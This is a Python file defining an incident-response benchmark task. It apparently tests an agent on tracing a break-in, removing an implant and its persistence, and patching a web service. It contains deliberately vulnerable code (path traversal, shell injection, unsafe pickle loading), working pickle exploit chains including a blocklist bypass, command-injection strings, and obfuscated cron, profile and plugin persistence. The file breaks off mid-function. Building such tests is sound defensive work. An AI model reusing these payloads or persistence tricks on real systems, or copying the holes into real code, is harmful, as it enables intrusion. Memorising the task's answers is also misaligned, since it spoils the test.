"""Remediation (hard): find how an attacker got into a service, remove the implant and its persistence, and fix the
vulnerability so that a replay of the attack fails."""

import base64
import json
import pickle
import random
import subprocess
import time
from datetime import datetime, timedelta
from urllib.parse import quote, urlencode

from cmo.codecheck import BATCH_OUTPUT_LIMIT, BATCH_TIMEOUT_SECONDS, BODY_READ_LIMIT, REQUEST_TIMEOUT_SECONDS
from cmo.sandbox import CONFINEMENT, IMAGE, Sandbox, SandboxError, capped
from cmo.tasks import (
    CHANGE_RULE, Scenario, Task, active_lines, change_health, changed_files, internal_ip, public_ip, record_baseline,
    shell, startup_pids, submit, unique_match, with_indicators, write_file,
)
from cmo.tasks.patch_service import ABSOLUTE_PREFIXES, ENCODINGS, PREFIXES, STEPS, edit
from cmo.tasks.persistence import CRON_DAEMON, CRON_SIDE_EFFECTS, cron_running, expected_pids, record_cron

PORT = 8080
APP_UID = "1001"  # user app in images/base/Dockerfile
APP_DIRECTORY = "/opt/svc"
APP_PATH = "/opt/svc/app.py"
PLUGINS = "/opt/svc/plugins"
DATA = "/srv/data"
LOG_PATH = "/var/log/svc/server.log"
RESTART_PATH = "/opt/svc/restart.sh"
CRONTAB = "/var/spool/cron/crontabs/app"
PROFILE = "/home/app/.profile"
SERVICE = f"python3 {APP_PATH}"
DAEMON = f"exec env PYTHONDONTWRITEBYTECODE=1 {SERVICE} >>{LOG_PATH} 2>&1"
RESTART = (
    "#!/bin/bash\n"
    f"pkill -u app -x -f '{SERVICE}'\n"
    "sleep 0.5\n"
    f"setsid -f setpriv --reuid=app --regid=app --init-groups bash -c '{DAEMON}'\n"
    "sleep 1\n"
)
ENDPOINT = r"\b(?:GET|POST|PUT|PATCH|DELETE) /[\w/-]*"

UNPICKLER = '''

class SessionUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if (module, name) == ("datetime", "datetime"):
            return datetime.datetime
        raise pickle.UnpicklingError(f"forbidden global {module}.{name}")
'''
APP = '''import datetime
import importlib.util
import io
import json
import os
import pickle
import shlex
import subprocess
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

DATA = "/srv/data"
PLUGINS = "/opt/svc/plugins"
plugins = {{}}
{unpickler}

def load_plugins():
    plugins.clear()
    for entry in sorted(os.listdir(PLUGINS)):
        if entry.endswith(".py"):
            spec = importlib.util.spec_from_file_location(entry[:-3], os.path.join(PLUGINS, entry))
            module = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(module)
            plugins[module.NAME] = module


class Handler(BaseHTTPRequestHandler):
    def reply(self, status, body):
        data = body.encode()
        self.send_response(status)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        url = urlparse(self.path)
        query = parse_qs(url.query)
        if url.path == "/health":
            return self.reply(200, "ok")
        if url.path == "/api/plugins":
            return self.reply(200, json.dumps(sorted(plugins)))
        if url.path.startswith("/api/x/") and url.path[len("/api/x/"):] in plugins:
            return self.reply(200, str(plugins[url.path[len("/api/x/"):]].handle(query)))
        if url.path == "/api/files":
            path = os.path.realpath(os.path.join(DATA, query.get("name", [""])[0]))
            if not path.startswith(DATA + "/") or not os.path.isfile(path):
                return self.reply(404, "not found")
            with open(path) as handle:
                return self.reply(200, handle.read())
        return self.reply(404, "not found")

    def do_POST(self):
        url = urlparse(self.path)
        data = self.rfile.read(int(self.headers.get("Content-Length", 0)))
        if url.path == "/api/files":
            return self.upload(parse_qs(url.query).get("name", [""])[0], data)
        if url.path == "/admin/diag":
            return self.diag(parse_qs(data.decode()).get("host", [""])[0])
        if url.path == "/api/session/import":
            return self.import_session(data)
        if url.path == "/admin/reload":
            load_plugins()
            self.log_message("reload plugins=%s", ",".join(sorted(plugins)))
            return self.reply(200, json.dumps(sorted(plugins)))
        return self.reply(404, "not found")

    def upload(self, name, data):
{upload}        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as handle:
            handle.write(data)
        self.log_message("upload name=%r bytes=%d", name, len(data))
        return self.reply(201, json.dumps({{"saved": name}}))

    def diag(self, host):
{diag}        self.log_message("diag host=%r rc=%d", host[:40], result.returncode)
        return self.reply(200 if result.returncode == 0 else 404, result.stdout)

    def import_session(self, data):
        try:
{load}            summary = {{"user": session["user"], "items": len(session["cart"]), "created": session["created"].isoformat()}}
        except Exception as error:
            self.log_message("import failed: %r", error)
            return self.reply(400, "bad session")
        self.log_message("import user=%r items=%d created=%s", summary["user"], summary["items"], summary["created"])
        return self.reply(200, json.dumps(summary))


load_plugins()
ThreadingHTTPServer(("0.0.0.0", 8080), Handler).serve_forever()
'''
UPLOAD_VULNERABLE = "        path = os.path.join(DATA, name)\n"
UPLOAD_SAFE = ('        path = os.path.realpath(os.path.join(DATA, name))\n'
               '        if not path.startswith(DATA + "/"):\n'
               '            return self.reply(400, "bad name")\n')
DIAG_VULNERABLE = '        result = subprocess.run(f"getent hosts {host}", shell=True, capture_output=True, text=True)\n'
# The safe handler still uses a shell, so that a quick read of the code finds two suspects instead of one.
DIAG_SAFE = '        result = subprocess.run(f"getent hosts {shlex.quote(host)}", shell=True, capture_output=True, text=True)\n'
DIAG_FIX = '        result = subprocess.run(["getent", "hosts", host], capture_output=True, text=True)\n'
LOAD_VULNERABLE = "            session = pickle.loads(data)\n"
LOAD_SAFE = "            session = SessionUnpickler(io.BytesIO(data)).load()\n"
# The fix of the oracle for the pickle variant, where the module has no SessionUnpickler.
LOAD_FIX = (
    "            class SessionUnpickler(pickle.Unpickler):\n"
    "                def find_class(self, module, name):\n"
    '                    if (module, name) == ("datetime", "datetime"):\n'
    "                        return datetime.datetime\n"
    '                    raise pickle.UnpicklingError(f"forbidden global {module}.{name}")\n\n'
    + LOAD_SAFE
)


def guard(condition: str, indent: int) -> str:
    return f"{' ' * indent}if {condition}:\n{' ' * (indent + 4)}return self.reply(400, \"rejected\")\n"


# For each vulnerable endpoint: the vulnerable and safe code, the oracle fix, a fix that a different responder could
# write, and fixes that fail: one that a variant of the attack passes, one that rejects legitimate requests.
VARIANTS = {
    "upload": {
        "endpoint": "POST /api/files", "vulnerable": UPLOAD_VULNERABLE, "safe": UPLOAD_SAFE, "fix": UPLOAD_SAFE,
        "alternative": ('        path = os.path.abspath(os.path.join(DATA, name))\n'
                        '        if os.path.commonpath([DATA, os.path.realpath(path)]) != DATA or path == DATA:\n'
                        '            return self.reply(400, "bad name")\n'),
        "blocklist": '        name = name.replace("../", "")\n' + UPLOAD_VULNERABLE,
        "too_strict": guard('".." in name or name.startswith("/")', 8) + UPLOAD_VULNERABLE,
    },
    "diag": {
        "endpoint": "POST /admin/diag", "vulnerable": DIAG_VULNERABLE, "safe": DIAG_SAFE, "fix": DIAG_FIX,
        "alternative": '        result = subprocess.run(["getent", "hosts", "--", host], capture_output=True, text=True)\n',
        "blocklist": guard('any(character in host for character in ";|&")', 8) + DIAG_VULNERABLE,
        "too_strict": guard('not re.fullmatch(r"[A-Za-z0-9.-]+", host)', 8) + DIAG_SAFE,
    },
    "import": {
        "endpoint": "POST /api/session/import", "vulnerable": LOAD_VULNERABLE, "safe": LOAD_SAFE, "fix": LOAD_FIX,
        "alternative": (
            "            class Restricted(pickle.Unpickler):\n"
            "                allowed = {('datetime', 'datetime'): datetime.datetime}\n\n"
            "                def find_class(self, module, name):\n"
            "                    if (module, name) not in self.allowed:\n"
            "                        raise pickle.UnpicklingError(name)\n"
            "                    return self.allowed[(module, name)]\n\n"
            "            session = Restricted(io.BytesIO(data)).load()\n"
        ),
        "blocklist": (
            "            class Filtered(pickle.Unpickler):\n"
            "                def find_class(self, module, name):\n"
            "                    if module in ('os', 'posix', 'subprocess', 'builtins'):\n"
            "                        raise pickle.UnpicklingError(module)\n"
            "                    return super().find_class(module, name)\n\n"
            "            session = Filtered(io.BytesIO(data)).load()\n"
        ),
        "too_strict": "            session = json.loads(data)\n",
    },
}
LOADER = '        if entry.endswith(".py"):\n'
ROOT_LOADER = '        if entry.endswith(".py") and os.stat(os.path.join(PLUGINS, entry)).st_uid == 0:\n'
# The alternative fixes need these modules. The edit adds them after the first import.
EXTRA_IMPORTS = {"diag": {"too_strict": "import re\n"}}
# "plugin" is a new plugin that drops and starts the implant, "trojan" a line that the attacker added to a legitimate plugin.
PERSISTENCE = ["cron", "profile", "plugin", "trojan"]

SKEL_PROFILE = '''# ~/.profile: executed by the command interpreter for login shells.
# This file is not read by bash(1), if ~/.bash_profile or ~/.bash_login
# exists.
# see /usr/share/doc/bash/examples/startup-files for examples.
# the files are located in the bash-doc package.

# the default umask is set in /etc/profile; for setting the umask
# for ssh logins, install and configure the libpam-umask package.
#umask 022

# if running bash
if [ -n "$BASH_VERSION" ]; then
    # include .bashrc if it exists
    if [ -f "$HOME/.bashrc" ]; then
\t. "$HOME/.bashrc"
    fi
fi

# set PATH so it includes user's private bin if it exists
if [ -d "$HOME/bin" ] ; then
    PATH="$HOME/bin:$PATH"
fi

# set PATH so it includes user's private bin if it exists
if [ -d "$HOME/.local/bin" ] ; then
    PATH="$HOME/.local/bin:$PATH"
fi
'''
# Legitimate entries that look like the attacker's: an encoded eval, a detached cron job, a plugin that runs a command.
PROFILE_LINES = ["export SVC_HOME=/opt/svc", "export SVC_ENV=production", "umask 027",
                 f'eval "$(echo {base64.b64encode(b"export SVC_LOG=/var/log/svc").decode()} | base64 -d)"']
CRON_LINES = ["0 4 * * * find /srv/data/tmp -type f -mtime +7 -delete 2>/dev/null", "30 5 * * 1 du -sh /srv/data >/dev/null 2>&1",
              """40 2 * * * setsid -f bash -c "exec nice -n 10 find /srv/data/inbox -name '*.part' -mmin +60 -delete" >/dev/null 2>&1"""]
CRON_HEADER = "# m h dom mon dow command\n"
PLUGIN_NAMES = ["cache_warm", "metrics_push", "session_gc", "geoip_update"]
IMPLANT_PLACES = ["/home/app/.cache/{folder}/{name}", "/home/app/.local/share/{folder}/{name}", "/var/tmp/.{folder}/{name}"]
IMPLANT_FOLDERS = ["fontconfig", "gvfs-meta", "tracker3", "pulse"]
IMPLANT_NAMES = ["fc-cache.dat", "metadata.db", "store.idx", "cookie"]
DISGUISES = ["[kworker/u8:1]", "[kworker/0:2H]", "[irq/24-ahci]", "[kthrotld]"]
# Python reads the implant from standard input, so its command line names no file. The lock on standard input (the
# file) lets only one copy run.
IMPLANT = '''import fcntl
import time

BUILD = "{token}"
BEACON = "{beacon}"
try:
    fcntl.flock(0, fcntl.LOCK_EX | fcntl.LOCK_NB)
except OSError:
    raise SystemExit
while True:
    time.sleep(2)
'''
DROPPER = '''import base64

NAME = "{name}"
_STAGE = "{stage}"
exec(base64.b64decode(_STAGE))


def handle(query):
    return "warm"
'''
STAGE = '''import base64, os, subprocess
if not os.path.exists({target!r}):
    os.makedirs(os.path.dirname({target!r}), exist_ok=True)
    with open({target!r}, "wb") as handle:
        handle.write(base64.b64decode({payload!r}))
subprocess.Popen(["bash", "-c", {launch!r}], start_new_session=True,
                 stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
'''
TROJAN = ('import subprocess; subprocess.Popen(["bash", "-c", bytes.fromhex("{launch}").decode()], start_new_session=True, '
          'stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)')
LEGITIMATE_PLUGINS = {
    "status.py": 'NAME = "status"\n\n\ndef handle(query):\n    return "ok {marker}"\n',
    "version.py": 'NAME = "version"\n\n\ndef handle(query):\n    return "{version}"\n',
    "search.py": ('NAME = "search"\nPRODUCTS = ["lamp", "chair", "desk", "shelf"]\n\n\n'
                  'def handle(query):\n    term = query.get("q", [""])[0]\n    return ",".join(p for p in PRODUCTS if term in p)\n'),
    "quota.py": ('import subprocess\n\nNAME = "quota"\n\n\ndef handle(query):\n'
                 '    return subprocess.run(["du", "-s", "/srv/data"], capture_output=True, text=True).stdout.split()[0]\n'),
}
LEGITIMATE_HOSTS = ["localhost", "::1", "127.0.0.1", "ip6-allnodes", "ff02::2"]
USERS = ["dana", "marco", "priya", "lena", "omar"]
SKUS = ["lamp-01", "chair-07", "desk-22", "shelf-03"]
READY_ATTEMPTS = 20
READY_SECONDS = 0.5
# The verifier checks the processes again after this wait, so that a delayed restart of the implant shows up.
RECHECK_SECONDS = 4
TRAVERSAL_COUNT = 120
INJECTION_COUNT = 60

# Runs in a new container of the trusted image in the network namespace of the task.
# http.client sends the target unchanged, so "../" and "//" reach the server as written.
REQUEST_SCRIPT = f"""
import base64, http.client, json, sys
port, requests = int(sys.argv[1]), json.loads(sys.argv[2])

def send(method, target, body):
    connection = http.client.HTTPConnection("127.0.0.1", port, timeout={REQUEST_TIMEOUT_SECONDS})
    data = base64.b64decode(body)
    try:
        connection.putrequest(method, target, skip_accept_encoding=True)
        connection.putheader("Content-Length", str(len(data)))
        connection.endheaders(data)
        response = connection.getresponse()
        return [response.status, response.read({BODY_READ_LIMIT}).decode(errors="replace")]
    except (OSError, http.client.HTTPException):
        return [0, ""]
    finally:
        connection.close()

print(json.dumps([send(*request) for request in requests]))
"""


def send(container: str, requests: list[tuple[str, str, bytes]]) -> list[tuple[int, str]]:
    """(status, body) for each (method, raw target, body), sent from a new container in the network namespace of
    `container`. Status 0 means no response."""
    encoded = [[method, target, base64.b64encode(body).decode()] for method, target, body in requests]
    arguments = ["run", "--rm", "--network", f"container:{container}", *CONFINEMENT, IMAGE,
                 "python3", "-c", REQUEST_SCRIPT, str(PORT), json.dumps(encoded)]
    try:
        output, returncode = capped(arguments, BATCH_OUTPUT_LIMIT, BATCH_TIMEOUT_SECONDS)
    except subprocess.TimeoutExpired as error:
        raise SandboxError(f"the request batch did not end in {BATCH_TIMEOUT_SECONDS}s") from error
    if returncode != 0:
        raise SandboxError(f"the request batch failed with exit code {returncode}")
    return [(status, body) for status, body in json.loads(output)]


def text_call(module: str, name: str, *arguments: str) -> str:
    """Protocol 0 pickle opcodes that call module.name(*arguments). The arguments must not contain a line break."""
    return f"c{module}\n{name}\n(" + "".join(f"V{argument}\n" for argument in arguments) + "tR"


def binary_call(module: str, name: str, *arguments: str) -> bytes:
    """The same call in protocol 4 opcodes (STACK_GLOBAL), without a "c" opcode that a text filter could find."""
    def string(text: str) -> bytes:
        data = text.encode()
        return b"\x8c" + bytes([len(data)]) + data
    return b"\x80\x04" + string(module) + string(name) + b"\x93(" + b"".join(map(string, arguments)) + b"tR."


def pickle_exploits(canary: str) -> list[bytes]:
    """Pickles that create `canary` when a service unpickles them, through different modules."""
    touch = f"touch {canary}"
    calls = [
        text_call("os", "system", touch),
        text_call("posix", "system", touch),
        text_call("subprocess", "getoutput", touch),
        text_call("builtins", "eval", f"__import__('os').system('{touch}')"),
        text_call("builtins", "exec", f"open('{canary}', 'w').close()"),
        text_call("io", "open", canary, "w"),
        text_call("codecs", "open", canary, "w"),
        text_call("shutil", "copyfile", "/etc/hostname", canary),
        "cbuiltins\ngetattr\n(" + text_call("pathlib", "Path", canary) + "Vtouch\ntR)R",
        "cbuiltins\ngetattr\n(" + text_call("importlib", "import_module", "os") + f"Vsystem\ntR(V{touch}\ntR",
        "(dVuser\n" + text_call("os", "system", touch) + "s",
    ]
    calls.append(text_call("cProfile", "run", f"open('{canary}', 'w').close()"))
    return [f"{call}.".encode() for call in calls] + [
        binary_call("os", "system", touch), binary_call("io", "open", canary, "w"), binary_call("shutil", "copyfile", "/etc/hostname", canary),
        # From protocol 4 on, a dotted name reaches os through any module that imports it, past a list of blocked modules.
        *(binary_call(module, "os.system", touch) for module in ("shlex", "glob", "logging")),
    ]


def injection_hosts(rng: random.Random, canary: str, marker: str) -> list[str]:
    """Values of `host` that run a command when a shell gets them."""
    # A redirect runs no command, but it still lets the shell write a file.
    hosts = ["localhost;id", f"$(touch {canary})", f"`touch {canary}`", f"localhost$(touch {canary})", f"x\ntouch {canary}",
             f"localhost >{canary}", f"nohost>{canary}"]
    commands = [f"echo {marker}", f"touch {canary}", f"echo${{IFS}}{marker}", f"sh -c 'touch {canary}'"]
    for _ in range(INJECTION_COUNT):
        separator = rng.choice([";", "|", "&&", "||", "\n", "&", " ;", "\r\n"])
        hosts.append(rng.choice(["localhost", "127.0.0.1", "", "nohost"]) + separator + rng.choice(commands))
    return hosts


def traversal_names(rng: random.Random, canary: str) -> list[str]:
    """Upload names that leave /srv/data in a vulnerable service, with mixed steps, depths and absolute paths."""
    targets = [f"tmp/{canary}", f"opt/svc/plugins/{canary}.py", f"home/app/{canary}"]
    names = [f"../../{target}" for target in targets] + [f"/{target}" for target in targets]
    for _ in range(TRAVERSAL_COUNT):
        target = rng.choice(targets)
        if rng.random() < 0.2:
            names.append(rng.choice(ABSOLUTE_PREFIXES) + target)
        else:
            names.append(rng.choice(PREFIXES) + "".join(rng.choice(STEPS) for _ in range(rng.randint(2, 6))) + target)
    return names


def canaries(variant: str, canary: str) -> list[str]:
    """Files that only a successful exploit creates. A traversal writes outside /srv/data, the others run a command."""
    if variant == "upload":
        return [f"/tmp/{canary}", f"{PLUGINS}/{canary}.py", f"/home/app/{canary}"]
    return [f"{DATA}/{canary}"]


def session(rng: random.Random, moment: datetime) -> dict:
    cart = [{"sku": rng.choice(SKUS), "qty": rng.randrange(1, 5)} for _ in range(rng.randrange(1, 5))]
    return {"user": rng.choice(USERS), "created": moment.replace(microsecond=0), "cart": cart}


def summary(item: dict) -> str:
    return json.dumps({"user": item["user"], "items": len(item["cart"]), "created": item["created"].isoformat()})


def log_line(ip: str, moment: datetime, text: str) -> str:
    """A line of the service log, in the format of BaseHTTPRequestHandler.log_message."""
    return f"{ip} - - [{moment:%d/%b/%Y %H:%M:%S}] {text}"


def request_line(ip: str, moment: datetime, method: str, target: str, status: int) -> str:
    return log_line(ip, moment, f'"{method} {target} HTTP/1.1" {status} -')


def touch(path: str, moment: datetime) -> str:
    return f"touch -h -d '@{int(moment.timestamp())}' '{path}'\n"


def app_code(variant: str) -> str:
    """The service code with only `variant` vulnerable."""
    code = {name: VARIANTS[name]["vulnerable" if name == variant else "safe"] for name in VARIANTS}
    return APP.format(upload=code["upload"], diag=code["diag"], load=code["import"],
                      unpickler="" if variant == "import" else UNPICKLER)


def patch(variant: str, kind: str) -> str:
    """A shell command that replaces the vulnerable code of `variant` with the code of `kind` in /opt/svc/app.py."""
    command = edit(VARIANTS[variant]["vulnerable"], VARIANTS[variant][kind], source=APP_PATH, target=APP_PATH)
    extra = EXTRA_IMPORTS.get(variant, {}).get(kind)
    return command + ("\n" + edit("import datetime\n", "import datetime\n" + extra, source=APP_PATH, target=APP_PATH) if extra else "")


def process_pattern(command: str) -> str:
    """A pkill pattern that matches exactly the command line `command`."""
    return "^" + command.replace("[", "\\[").replace("]", "\\]") + "$"


def service_files(code: str, plugins: dict[str, str], files: dict[str, str]) -> str:
    """Setup of the service code, its plugins and its data. The live container and the copy of the verifier both use
    it, so that a fix that checks the owner or the mode of a file sees the same files in both."""
    return (
        write_file(APP_PATH, code)
        + "".join(write_file(f"{PLUGINS}/{name}", content) for name, content in plugins.items())
        + f"chown app:app {PLUGINS}\n"
        + "".join(write_file(f"{DATA}/{name}", content, owner="app") for name, content in files.items())
        + f"chown -R app:app {DATA}\n"
    )


class Reattack(Task):
    name = "reattack"
    tier = "hard"
    max_steps = 50
    # Seeds 0 to 2 cover the three variants with the trojan, seed 3 a run without it.
    scoring_seeds = [0, 1, 2, 3]
    # cron needs SETUID, SETGID and AUDIT_WRITE to run a job; setpriv in restart.sh needs SETUID and SETGID.
    capabilities = ["CHOWN", "DAC_OVERRIDE", "FOWNER", "KILL", "SETUID", "SETGID", "AUDIT_WRITE"]
    prompt = (
        "You are the incident responder on host srv01. At 03:12 the monitoring saw an unknown process that runs "
        f"as user app. The service on port {PORT} runs as app (code in {APP_DIRECTORY}, logs in /var/log/svc/). "
        "Find out how the attacker got in, remove every implant, access and persistence of the attacker, and fix "
        f"the vulnerability so that the same attack and variants of it do not work again. Make the fix only in {APP_PATH}, "
        f"and restart the service with {RESTART_PATH}, so that exactly one service process runs as app. Each endpoint "
        "and each legitimate plugin must keep working for legitimate clients, with the request formats that they use "
        "today, so do not disable an endpoint. Keep every legitimate file, plugin, scheduled job and startup entry, "
        "and give each legitimate file that the attacker changed its exact original content again. "
        "Leave no process that you started running. After the episode, the verifier replays the attack and variants "
        "of it against the running service and against a copy of the code, and checks a few seconds later that no "
        f"attacker process came back. {CHANGE_RULE} You have {max_steps} steps: each command and the submission count as "
        "one step. Then submit the vulnerable endpoint as `METHOD PATH`, "
        "for example `GET /api/status`."
    )
    side_effects = (APP_PATH, "/var/log/svc/", f"{DATA}/", *CRON_SIDE_EFFECTS)

    def generate(self, seed: int) -> Scenario:
        rng = random.Random(seed)
        # Seeds 0 to 11 cover all pairs of variant and left-out mechanism, because 3 and 4 have no common divisor.
        variant = list(VARIANTS)[seed % len(VARIANTS)]
        left_out = PERSISTENCE[seed % len(PERSISTENCE)]
        mechanisms = [mechanism for mechanism in PERSISTENCE if mechanism != left_out]
        rng.shuffle(mechanisms)
        attacker, admin = public_ip(rng), public_ip(rng)
        token = rng.randbytes(8).hex()
        implant = rng.choice(IMPLANT_PLACES).format(folder=rng.choice(IMPLANT_FOLDERS), name=rng.choice(IMPLANT_NAMES))
        disguise = rng.choice(DISGUISES)
        launch = f"exec -a '{disguise}' python3 - <{implant}"
        implant_code = IMPLANT.format(token=token, beacon=f"{public_ip(rng)}:{rng.choice([443, 8443, 9001])}")
        implant_base64 = base64.b64encode(implant_code.encode()).decode()
        # Each persistence entry encodes the launch in its own way, so that no text found in one entry finds the next.
        hook_base64 = base64.b64encode(f'(setsid -f bash -c "{launch}" >/dev/null 2>&1 &)'.encode()).decode()
        cron_base64 = base64.b64encode(launch.encode()).decode()
        stage = base64.b64encode(STAGE.format(target=implant, payload=implant_base64, launch=launch).encode()).decode()
        trojan_line = TROJAN.format(launch=launch.encode().hex())
        plugin_name = rng.choice(PLUGIN_NAMES)
        plugin = f"{PLUGINS}/{plugin_name}.py" if "plugin" in mechanisms else None
        marker = rng.randbytes(6).hex()
        version = f"svc 3.{rng.randrange(1, 9)}.{rng.randrange(0, 20)}"
        plugins = {name: content.format(marker=marker, version=version) for name, content in LEGITIMATE_PLUGINS.items()}
        answers = {"status": f"ok {marker}", "version": version, "search?q=ch": "chair"}
        trojan = None
        if "trojan" in mechanisms:
            name = rng.choice(sorted(plugins))
            lines = plugins[name].splitlines(keepends=True)
            position = next(index for index, line in enumerate(lines) if line.startswith("NAME = ")) + 1
            trojan = (f"{PLUGINS}/{name}", "".join([*lines[:position], trojan_line + "\n", *lines[position:]]))

        day = datetime(2026, 4, 1) + timedelta(days=rng.randrange(200))
        alert = day + timedelta(hours=3, minutes=12, seconds=rng.randrange(60))
        attack = alert - timedelta(minutes=rng.uniform(5, 9))
        installed = alert - timedelta(seconds=rng.randrange(20, 50))
        old = day - timedelta(days=rng.randrange(20, 60))
        files = {f"reports/{day:%Y-%m}/q{quarter}..q{quarter + 1}.csv": f"quarter,{rng.randrange(1000, 9999)}\n" for quarter in (1, 2, 3)}
        files |= {f"inbox/invoice-{rng.randrange(100, 999)}.txt": f"invoice {rng.randbytes(4).hex()}\n" for _ in range(3)}
        files["exports/stock..latest.csv"] = f"sku,qty\nlamp-01,{rng.randrange(10, 99)}\n"

        events: list[tuple[datetime, str]] = []

        def request(moment: datetime, ip: str, method: str, target: str, status: int, message: str | None = None) -> None:
            if message:
                events.append((moment, log_line(ip, moment, message)))
            events.append((moment, request_line(ip, moment, method, target, status)))

        def reload_names(moment: datetime) -> str:
            attacker_plugins = [plugin_name] if plugin and moment >= installed else []
            return ",".join(sorted([*(name[:-3] for name in plugins), *attacker_plugins]))

        def legitimate(moment: datetime, kind: str) -> None:
            client = internal_ip(rng)
            if kind == "download":
                request(moment, client, "GET", f"/api/files?name={quote(rng.choice(list(files)))}", 200)
            elif kind == "upload":
                name = rng.choice(list(files))
                request(moment, client, "POST", f"/api/files?name={quote(name)}", 201, f"upload name={name!r} bytes={len(files[name])}")
            elif kind == "import":
                item = session(rng, moment - timedelta(minutes=rng.randrange(5, 600)))
                fields = json.loads(summary(item))
                request(moment, client, "POST", "/api/session/import", 200,
                        f"import user={fields['user']!r} items={fields['items']} created={fields['created']}")
            elif kind == "plugin":
                request(moment, client, "GET", f"/api/x/{rng.choice(['status', 'version', 'search?q=la', 'quota'])}", 200)
            elif kind == "diag":
                request(moment, admin, "POST", "/admin/diag", 200, f"diag host={rng.choice(LEGITIMATE_HOSTS)!r} rc=0")
            else:
                request(moment, admin, "POST", "/admin/reload", 200, f"reload plugins={reload_names(moment)}")

        kinds = ["download"] * 8 + ["upload"] * 3 + ["import"] * 4 + ["plugin"] * 3 + ["diag"] * 2 + ["reload"]
        for _ in range(rng.randrange(220, 300)):
            legitimate(day - timedelta(hours=9) + timedelta(minutes=rng.uniform(0, 900)), rng.choice(kinds))
        # Legitimate admin work around the time of the attack, on the same endpoints.
        for kind in ["diag", "diag", "reload", "upload", "import", "diag"]:
            legitimate(alert + timedelta(minutes=rng.uniform(-25, 15)), kind)

        # The attacker probes each endpoint. Only the response of the vulnerable one shows success.
        request(attack, attacker, "GET", "/api/plugins", 200)
        request(attack + timedelta(seconds=4), attacker, "GET", "/api/x/version", 200)
        probe = f"../../tmp/.{rng.randbytes(3).hex()}"
        probes = {
            "upload": ("POST", f"/api/files?name={probe}", 201, f"upload name={probe!r} bytes=0") if variant == "upload"
            else ("POST", f"/api/files?name={probe}", 400, None),
            "diag": ("POST", "/admin/diag", 200, "diag host='localhost;id' rc=0") if variant == "diag"
            else ("POST", "/admin/diag", 404, "diag host='localhost;id' rc=2"),
            "import": ("POST", "/api/session/import", 400,
                       "import failed: TypeError(\"'int' object is not subscriptable\")" if variant == "import"
                       else "import failed: UnpicklingError('forbidden global os.system')"),
        }
        order = list(probes)
        rng.shuffle(order)
        for index, kind in enumerate(order):
            request(attack + timedelta(seconds=30 + 25 * index), attacker, *probes[kind])
        stager = f"{PLUGINS}/{plugin_name}.py"
        if variant == "upload":
            name = f"../..{stager}"
            request(attack + timedelta(minutes=2), attacker, "POST", f"/api/files?name={name}", 201, f"upload name={name!r} bytes={len(DROPPER) + len(stage)}")
            request(installed, attacker, "POST", "/admin/reload", 200, f"reload plugins={','.join(sorted([*(n[:-3] for n in plugins), plugin_name]))}")
        elif variant == "diag":
            installer = base64.b64encode(f"mkdir -p {implant.rsplit('/', 1)[0]}\n".encode()).decode()
            request(installed, attacker, "POST", "/admin/diag", 200, f"diag host={('x;echo ' + installer + '|base64 -d|bash')[:40]!r} rc=0")
        else:
            request(installed, attacker, "POST", "/api/session/import", 400, "import failed: TypeError(\"'int' object is not subscriptable\")")
        events.sort(key=lambda event: event[0])
        log = "".join(f"{line}\n" for _, line in events)

        crontab = CRON_HEADER + "".join(f"{line}\n" for line in CRON_LINES)
        if "cron" in mechanisms:
            lines = crontab.splitlines(keepends=True)
            lines.insert(rng.randrange(1, len(lines) + 1), f'*/10 * * * * setsid -f bash -c "$(echo {cron_base64} | base64 -d)" >/dev/null 2>&1\n')
            crontab = "".join(lines)
        additions = list(PROFILE_LINES)
        if "profile" in mechanisms:
            additions.insert(rng.randrange(len(additions) + 1), f'eval "$(echo {hook_base64} | base64 -d)" 2>/dev/null')
        profile = SKEL_PROFILE + "\n" + "".join(f"{line}\n" for line in additions)

        # The attacker gives each file it wrote the time stamp of the legitimate files.
        attacker_files = [CRONTAB, PROFILE, implant, *([plugin] if plugin else []), *([trojan[0]] if trojan else [])]
        setup = (
            service_files(app_code(variant), plugins, files)
            + write_file(RESTART_PATH, RESTART, mode="755")
            + write_file(LOG_PATH, log, owner="app")
            + write_file(CRONTAB, crontab, mode="600") + f"chown app:crontab {CRONTAB}\n"
            + write_file(PROFILE, profile, owner="app")
            + write_file(implant, implant_code, owner="app")
            + f"chown -R app:app /home/app {implant.rsplit('/', 1)[0]}\n"
            + (write_file(plugin, DROPPER.format(name=plugin_name, stage=stage), owner="app") if plugin else "")
            # The attacker cannot write the file of root, but it can replace it in the plugin directory of app.
            + (f"rm -f {trojan[0]}\n" + write_file(trojan[0], trojan[1], owner="app") if trojan else "")
            + "".join(touch(path, old) for path in [APP_PATH, RESTART_PATH, *(f"{PLUGINS}/{name}" for name in plugins), *attacker_files])
            + "".join(touch(f"{DATA}/{name}", day - timedelta(hours=rng.uniform(1, 200))) for name in files)
            + touch(LOG_PATH, events[-1][0])
        )
        return Scenario(
            truth={
                "variant": variant, "mechanisms": mechanisms, "endpoint": VARIANTS[variant]["endpoint"], "implant": implant,
                "token": token, "launch": launch, "process": f"{disguise} -", "hook": hook_base64, "cron": cron_base64,
                "stage": stage, "trojan": trojan[0] if trojan else None, "trojan_line": trojan_line, "plugin": plugin,
                "plugins": plugins, "answers": answers, "files": files, "crontab": crontab, "profile": profile, "attacker": attacker,
            },
            setup=setup,
            daemons=[("root", f"exec {CRON_DAEMON}"), ("app", DAEMON), ("app", launch)],
        )

    def attack_paths(self, scenario):
        truth = scenario.truth
        return [CRONTAB, PROFILE, truth["implant"], *(path for path in (truth["plugin"], truth["trojan"]) if path)]

    def observe(self, sandbox, scenario):
        record_cron(sandbox, scenario)
        startup_pids(sandbox, [SERVICE])
        record_baseline(self, sandbox, scenario)

    def checkpoints(self, sandbox, scenario, answer):
        result = self._verify(sandbox, scenario)
        return {**result["remediation"], "finding": unique_match(answer, ENDPOINT) == scenario.truth["endpoint"]}

    def health(self, sandbox, scenario):
        result = self._verify(sandbox, scenario)
        return {"remediation complete": all(result["remediation"].values()), **result["health"]}

    def _allowed_pids(self, sandbox: Sandbox, scenario: Scenario) -> tuple[set[str], list[tuple[str, str]]]:
        """The PIDs that may run (see persistence.expected_pids) plus the service, and the (pid, uid) of each process
